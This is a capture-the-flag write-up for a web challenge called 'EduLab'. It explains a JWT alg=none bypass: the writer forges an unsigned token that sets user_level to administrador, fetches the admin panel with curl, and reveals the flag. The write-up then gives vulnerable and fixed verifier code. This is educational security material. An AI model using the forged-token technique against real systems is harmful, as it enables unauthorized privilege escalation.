# Reto 2 — EduLab: Ascenso a administrador

- **Category:** Web (Fácil) — 100 pts, 32 solves
- **Author:** emanuelle
- **Instance:** http://chals.tropicalhunters.com:9015
- **Flag:** `TH{jwt_s1n_f1rma_alumno_es_admin}`

## Statement (verbatim)

> Dentro del campus EduLab, la sesión del estudiante ana se guarda en una cookie
> con formato JWT (edulab_token). El panel de administración en /admin solo lo ven
> las administradoras.
>
> La sesión dice tu rol en el campo user_level. Revisa cómo valida el servidor ese
> token... y consigue entrar al panel de administración.

## Vulnerability

**JWT `alg=none` — signature verification bypass.**

The server decodes the token and trusts the payload's `user_level` claim, but it
does not verify the signature against a server-side secret. Because the `alg`
header is taken from the token itself, an attacker can:

1. Set `"alg": "none"` in the header.
2. Emit the token with **no signature segment at all** (or an empty one).
3. Rewrite `user_level` to `administrador`.

The verifier accepts the unsigned token, so the role claim is attacker-controlled.

## Exploitation

### 1. Observe the legitimate token

Logging in as `ana` yields a well-formed HS256 token:

```
header:   {"alg":"HS256","typ":"JWT"}
payload:  {"sub":"1001","username":"ana","user_level":"estudiante"}
```

`GET /admin` with it returns HTTP 200 but the body renders:

```
🔒 Panel de administración
403 — Acceso restringido. Esta sección es solo para administradores.
```

So the role gate reads `user_level` from the token.

### 2. Forge an unsigned token

```
header:   {"alg":"none","typ":"JWT"}
payload:  {"sub":"1001","username":"ana","user_level":"administrador"}
signature: (empty)
```

Both `"<header>.<payload>."` and `"<header>.<payload>"` are accepted.

### 3. Read the admin panel

```sh
curl -s -H "Cookie: edulab_token=<forged>" http://chals.tropicalhunters.com:9015/admin
```

The 403 disappears, the page renders the user-management table, and the flag is
printed above it:

```json
{"flag":"TH{jwt_s1n_f1rma_alumno_es_admin}"}
```

Rendered as `TH{jwt_s1n_f1rma_alumno_es_admin}`.

## Root cause

The verifier honours the attacker-supplied `alg` header instead of enforcing the
algorithm it expects:

```js
// broken — "none" disables verification entirely
const payload = jwt.decode(token);            // decodes, never verifies
if (payload.user_level === "administrador") allow();
```

Corrected:

```js
// fixed — algorithm is a server-side constant, never client input
const payload = jwt.verify(token, SECRET, { algorithms: ["HS256"] });
if (payload.user_level === "administrador") allow();
```

Key takeaways:

1. **Never trust the `alg` header.** The algorithm must be pinned by the server.
   `alg=none` is the canonical JWT failure — the token verifies itself.
2. **Decoding is not verifying.** `jwt.decode()` only base64-decodes; it proves
   nothing about integrity. Use `verify()`.
3. **Claims are only as trustworthy as the signature over them.** `user_level`
   is authorization data — if an attacker can rewrite it, they choose their role.
4. **Even a correct signature is not enough** if the secret is weak, but that is a
   separate concern; here verification was skipped entirely.

## Reproduce

```sh
python3 solve.py          # or: python3 reto2/solve.py
```

The script forges an `alg=none` token with `user_level: administrador`, requests
`/admin`, and prints the flag.

> Shared lab instance, resets every 30 minutes. The vulnerability is in the
> verifier, so the exploit is unaffected by the reset.
